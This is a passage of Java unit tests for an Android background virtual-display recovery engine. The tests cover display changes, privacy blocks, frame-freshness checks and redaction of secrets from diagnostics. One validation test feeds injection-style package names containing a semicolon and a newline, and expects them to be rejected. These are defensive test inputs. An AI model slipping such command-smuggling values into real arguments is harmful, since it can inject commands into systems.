    public void recovery_refusesToContinueOnAnotherPositiveDisplayAfterAllocationOrRetry() {
        FakeProbeAdapter allocatedElsewhere = new FakeProbeAdapter() {
            @Override public int tryRecreateVirtualDisplay() {
                displayId = 15;
                return 12;
            }
        };
        allocatedElsewhere.serviceAlive = allocatedElsewhere.permissionGranted = true;
        assertEquals("DISPLAY_CHANGED", error(recover(allocatedElsewhere)));
        assertEquals(0, allocatedElsewhere.launchAttempts);

        FakeProbeAdapter replaced = new FakeProbeAdapter() {
            @Override public void pauseBeforeRecheck(long millis) {
                displayId = 101;
                firstFrameValid = true;
            }
        };
        replaced.serviceAlive = replaced.permissionGranted = replaced.targetForeground = true;
        replaced.displayId = 11;
        assertEquals("DISPLAY_CHANGED", error(recover(replaced)));
        assertEquals(0, replaced.launchAttempts);
        assertEquals(1, replaced.frameChecks);
    }

    @Test
    public void recovery_obeysPrivacyCancellationFreezingAndDisplayOccupancy() {
        for (BlockReason reason : new BlockReason[]{BlockReason.PRIVACY_SHIELD, BlockReason.CANCELLED,
                BlockReason.BACKGROUND_RESTRICTED, BlockReason.TARGET_SUSPENDED}) {
            FakeProbeAdapter probe = new FakeProbeAdapter() {
                @Override public BlockReason blockReason(Stage stage, int id, String pkg) { return reason; }
            };
            RecoveryOutcome stopped = recover(probe);
            assertEquals(reason.name(), error(stopped));
            assertEquals(0, probe.serviceChecks);
            assertTrue(stopped.recoveryActionsAttempted.isEmpty());
        }
        for (BlockReason reason : new BlockReason[]{BlockReason.MAIN_DISPLAY_BUSY, BlockReason.DISPLAY_BUSY,
                BlockReason.LOCAL_ONLY, BlockReason.SENSITIVE_SCREEN}) {
            FakeProbeAdapter probe = new FakeProbeAdapter() {
                @Override public BlockReason avoidRecovery(Stage stage, int id, String pkg) { return reason; }
            };
            probe.serviceAlive = probe.permissionGranted = true;
            probe.displayId = 8;
            RecoveryOutcome stopped = recover(probe);
            assertEquals(reason.name(), error(stopped));
            assertEquals(0, probe.launchAttempts);
            assertEquals(0, probe.frameChecks);
        }
    }

    @Test
    public void recovery_noActionsOnInvalidTargetNullAdapterOrInterruptedWorker() {
        for (String invalid : new String[]{"", "bad;name", "com.app\nextra", "com.app/.Activity", "bad path"}) {
            FakeProbeAdapter probe = readyProbe();
            RecoveryOutcome result = BgDisplayRecoveryEngine.attemptOfflineRecovery(probe, invalid);
            assertFalse(result.ready);
            assertTrue(result.recoveryActionsAttempted.isEmpty());
            assertEquals(0, probe.frameChecks);
        }
        assertEquals("ADAPTER_NULL", error(BgDisplayRecoveryEngine.recoverOnDevice(null, PKG)));
        FakeProbeAdapter interrupted = new FakeProbeAdapter() {
            @Override public void pauseBeforeRecheck(long millis) throws InterruptedException {
                throw new InterruptedException("user stopped");
            }
        };
        try {
            assertEquals("CANCELLED", error(recover(interrupted)));
            assertTrue(Thread.currentThread().isInterrupted());
        } finally {
            Thread.interrupted();
        }
    }

    @Test
    public void recovery_exceptionsUseStableCodesAndNeverLeakDeviceText() throws Exception {
        FakeProbeAdapter security = new FakeProbeAdapter() {
            @Override public boolean isPermissionGranted() {
                throw new SecurityException("secret-token /data/user/0/notes https://example.invalid");
            }
            @Override public String getDiagnosticMetadata() { return "SECRET-IMEI"; }
        };
        security.serviceAlive = true;
        RecoveryOutcome denied = recover(security);
        assertEquals("SECURITY_EXCEPTION", error(denied));
        assertEquals(RecoveryStatus.NEEDS_USER_ONE_TAP_FIX, denied.status);
        assertEquals(0, security.displayChecks);
        String text = BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(denied);
        String json = BgDisplayRecoveryEngine.buildLocalDiagnosticJson(denied).toString();
        for (String value : Arrays.asList(text, json, denied.failureSummary)) {
            assertFalse(value.contains(PKG));
            assertFalse(value.contains("secret-token"));
            assertFalse(value.contains("/data/"));
            assertFalse(value.contains("SECRET-IMEI"));
            assertFalse(value.contains("https://"));
        }
        assertEquals(5, BgDisplayRecoveryEngine.buildLocalDiagnosticJson(denied).getJSONArray("stages").length());
        FakeProbeAdapter binder = new FakeProbeAdapter() {
            @Override public boolean isDaemonServiceAlive() {
                throw new IllegalStateException("private", new android.os.DeadObjectException());
            }
        };
        assertEquals("DEAD_OBJECT", error(recover(binder)));
        FakeProbeAdapter surface = new FakeProbeAdapter() {
            @Override public int tryRecreateVirtualDisplay() {
                throw new IllegalStateException("Surface released /private/device-id");
            }
        };
        surface.serviceAlive = surface.permissionGranted = true;
        RecoveryOutcome failed = recover(surface);
        assertEquals("SURFACE_INVALID", error(failed));
        assertFalse(BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(failed).contains("/private"));
    }

    @Test
    public void recovery_wirelessDebuggingOffIsDiagnosticOnlyAndLocalHistoryIsBounded() {
        FakeProbeAdapter offline = new FakeProbeAdapter() {
            @Override public boolean wirelessDebuggingOff() { return true; }
        };
        RecoveryOutcome failed = recover(offline);
        assertEquals("WIRELESS_DEBUG_OFF", error(failed));
        assertEquals(RecoveryStatus.NEEDS_USER_ONE_TAP_FIX, failed.status);
        PreferencesFixture fixture = new PreferencesFixture();
        Context context = fixture.context();
        for (int i = 0; i < 11; i++) assertTrue(BgDisplayRecoveryEngine.saveLocalFailure(context, failed));
        assertEquals(9, fixture.values.size());
        assertEquals(3, fixture.values.get("next"));
        assertFalse(fixture.values.toString().contains(PKG));
        assertFalse(BgDisplayRecoveryEngine.saveLocalFailure(context, recover(readyProbe())));
    }

    @Test
    public void displayProbe_matchesExactDisplaySectionAndRequiresVacancy() {
        String report = "Display #0 (activities from top to bottom):\n"
                + " mResumedActivity: ActivityRecord{ abc u0 com.example.main/.Main }\n"
                + "Display #10 (activities from top to bottom):\n"
                + " topResumedActivity=ActivityRecord{ 123 u10 " + PKG + "/.Browser }\n"
                + "Display #1 (activities from top to bottom):\n";
        assertEquals(PKG, BgDisplayRecoveryEngine.readDisplayState(report, 10).foreground);
        assertEquals("", BgDisplayRecoveryEngine.readDisplayState(report, 1).foreground);
        assertTrue(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report, 1, PKG));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report, 0, PKG));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report, 10, PKG));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report, 1, "com.example.main"));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report, 2, PKG));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay("Display #1", 1, PKG));
        assertFalse(BgDisplayRecoveryEngine.mayLaunchOnVacantDisplay(report + " * Task{123}", 1, PKG));
    }

    @Test
    public void frameEvidence_staticCacheOrDifferentTargetNeverProvesAFirstFrame() {
        BgDisplayRecoveryEngine.FrameEvidence evidence = new BgDisplayRecoveryEngine.FrameEvidence();
        int[] pageA = new int[16 * 16];
        int[] pageB = new int[16 * 16];
        Arrays.fill(pageA, 0xff101010);
        Arrays.fill(pageB, 0xff101010);
        Arrays.fill(pageA, 0, 64, 0xffeeeeee);
        Arrays.fill(pageB, 64, 128, 0xffeeeeee);
        assertFalse(evidence.observe(7, PKG, pageA, 16, 16));
        assertTrue(evidence.isFreshnessUnknown());
        assertFalse(evidence.observe(7, PKG, pageA.clone(), 16, 16));
        assertTrue(evidence.isFreshnessUnknown());
        assertFalse(evidence.observe(8, PKG, pageB, 16, 16));
        assertFalse(evidence.observe(8, "com.example.other", pageA, 16, 16));
        assertTrue(evidence.observe(8, "com.example.other", pageB, 16, 16));
        assertFalse(evidence.isFreshnessUnknown());
        assertFalse(evidence.observe(8, "com.example.other", pageB.clone(), 16, 16));
        assertTrue(evidence.isFreshnessUnknown());
        assertFalse(evidence.observe(0, PKG, pageA, 16, 16));
        assertFalse(evidence.isFreshnessUnknown());
        assertFalse(evidence.observe(8, "com.example.other", pageA, 16, 16));
    }

    @Test
    public void recovery_validButUnconfirmedMustSampleThenCheckBeforeEachRetry() {
        List<String> events = new ArrayList<>();
        FakeProbeAdapter probe = new FakeProbeAdapter() {
            @Override public boolean isFirstFrameValid(int id) {
                events.add("sample");
                return true;
            }
            @Override public boolean isFrameFreshnessUnknown() {
                events.add("check");
                return true;
            }
        };
        probe.serviceAlive = probe.permissionGranted = probe.targetForeground = true;
        probe.displayId = 7;
        probe.warmupSucceeds = true;
        RecoveryOutcome outcome = recover(probe);
        assertFalse(outcome.ready);
        assertEquals(RecoveryStatus.FAILED_LOCAL_DIAGNOSTIC, outcome.status);
        assertEquals(Stage.FIRST_FRAME_VALID, outcome.failedStage);
        assertEquals("FRAME_FRESHNESS_UNCONFIRMED", error(outcome));
        assertEquals(Arrays.asList("sample", "check", "sample", "check",
                "sample", "check", "sample", "check"), events);
        assertEquals(Arrays.asList(120L, 240L, 480L), probe.pauses);
        assertEquals(0, probe.launchAttempts);
        assertFalse(outcome.mainDisplayTouched);
        assertTrue(BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(outcome).contains("页面自然更新"));
    }

    @Test
    public void recovery_validButUnconfirmedOnlyRecoversAfterFreshSampleAndFullReprobe() {
        FakeProbeAdapter probe = new FakeProbeAdapter() {
            @Override public boolean isFrameFreshnessUnknown() { return frameChecks == 1; }
        };
        probe.serviceAlive = probe.permissionGranted = probe.targetForeground = probe.firstFrameValid = true;
        probe.displayId = 7;
        probe.warmupSucceeds = true;
        RecoveryOutcome outcome = recover(probe);
        assertEquals(RecoveryStatus.RECOVERED, outcome.status);
        assertTrue(outcome.ready);
        assertEquals(2, probe.frameChecks);
        assertTrue(probe.serviceChecks >= 2);
        assertTrue(probe.permissionChecks >= 2);
        assertEquals(Collections.singletonList("warmup_first_frame"), outcome.recoveryActionsAttempted);
        assertEquals(7, outcome.displayId);
    }

    @Test
    public void recovery_exceptionReadingFreshnessOfValidFrameFailsClosed() {
        FakeProbeAdapter probe = new FakeProbeAdapter() {
            @Override public boolean isFrameFreshnessUnknown() {
                throw new SecurityException("sensitive device metadata");
            }
        };
        probe.serviceAlive = probe.permissionGranted = probe.targetForeground = probe.firstFrameValid = true;
        probe.displayId = 7;
        RecoveryOutcome outcome = recover(probe);
        assertFalse(outcome.ready);
        assertEquals(Stage.FIRST_FRAME_VALID, outcome.failedStage);
        assertEquals("SECURITY_EXCEPTION", error(outcome));
        assertTrue(outcome.recoveryActionsAttempted.isEmpty());
        assertFalse(BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(outcome).contains("sensitive device metadata"));
    }

    @Test
    public void recovery_staticPageIsUnconfirmedAndNeverClaimedFresh() throws Exception {
        FakeProbeAdapter cached = new FakeProbeAdapter() {
            @Override public boolean isFrameFreshnessUnknown() { return true; }
        };
        cached.serviceAlive = cached.permissionGranted = cached.targetForeground = true;
        cached.displayId = 12;
        RecoveryOutcome outcome = recover(cached);
        assertFalse(outcome.ready);
        assertEquals(4, cached.frameChecks);
        assertEquals("FRAME_FRESHNESS_UNCONFIRMED", error(outcome));
        assertTrue(BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(outcome).contains("静态缓存"));
        assertFalse(BgDisplayRecoveryEngine.buildLocalDiagnosticJson(outcome).getBoolean("frameTimestampVerified"));
    }

    @Test
    public void frameProbe_rejectsBlackTransparentFlatAndSingleNoisyPixel() {
        int[] pixels = new int[1000];
        assertFalse(BgDisplayRecoveryEngine.hasFrameContent(null));
        assertFalse(BgDisplayRecoveryEngine.hasFrameContent(pixels));
        Arrays.fill(pixels, 0xff000000);
        assertFalse(BgDisplayRecoveryEngine.hasFrameContent(pixels));
        pixels[6] = 0xffffffff;
        assertFalse(BgDisplayRecoveryEngine.hasFrameContent(pixels));
        Arrays.fill(pixels, 0xffffffff);
        assertFalse(BgDisplayRecoveryEngine.hasFrameContent(pixels));
        Arrays.fill(pixels, 0, 150, 0xff112233);
        assertTrue(BgDisplayRecoveryEngine.hasFrameContent(pixels));
    }

    private static class FakeProbeAdapter implements BgDisplayRecoveryEngine.ProbeAdapter {
        int serviceChecks, permissionChecks, displayChecks, frameChecks, launchAttempts;
        final List<Long> pauses = new ArrayList<>();

        @Override public void pauseBeforeRecheck(long millis) throws InterruptedException {
            pauses.add(millis);
        }

        boolean serviceAlive;
        boolean permissionGranted;
        int displayId = -1;
        boolean targetForeground;
        boolean firstFrameValid;

        boolean reconnectSucceeds;
        boolean refreshPermissionSucceeds;
        int recreateDisplayReturnsId = -1;
        boolean launchSucceeds;
        boolean warmupSucceeds;

        @Override
        public boolean isDaemonServiceAlive() {
            serviceChecks++;
            return serviceAlive;
        }

        @Override
        public boolean isPermissionGranted() {
            permissionChecks++;
            return permissionGranted;
        }

        @Override
        public int getAllocatedVirtualDisplayId() {
            displayChecks++;
            return displayId;
        }

        @Override
        public boolean isTargetAppForegroundOnDisplay(int displayId, String targetPackage) {
            return this.displayId > 0 && this.displayId == displayId && targetForeground;
        }

        @Override
        public boolean isFirstFrameValid(int displayId) {
            frameChecks++;
            return this.displayId > 0 && this.displayId == displayId && firstFrameValid;
        }

        @Override
        public boolean tryReconnectDaemonService() {
            if (reconnectSucceeds) {
                serviceAlive = true;
                return true;
            }
            return false;
        }

        @Override
        public boolean tryRefreshPermissionBinding() {
            if (refreshPermissionSucceeds) {
                permissionGranted = true;
                return true;
            }
            return false;
        }

        @Override
        public int tryRecreateVirtualDisplay() {
            if (recreateDisplayReturnsId > 0) {
                displayId = recreateDisplayReturnsId;
                return displayId;
            }
            return -1;
        }

        @Override
        public boolean tryLaunchTargetOnVirtualDisplay(int displayId, String targetPackage) {
            launchAttempts++;
            if (launchSucceeds && displayId > 0) {
                targetForeground = true;
                return true;
            }
            return false;
        }

        @Override
        public boolean tryWarmupFirstFrame(int displayId, String targetPackage) {
            if (warmupSucceeds && displayId > 0) {
                firstFrameValid = true;
                return true;
            }
            return false;
        }
    }
}
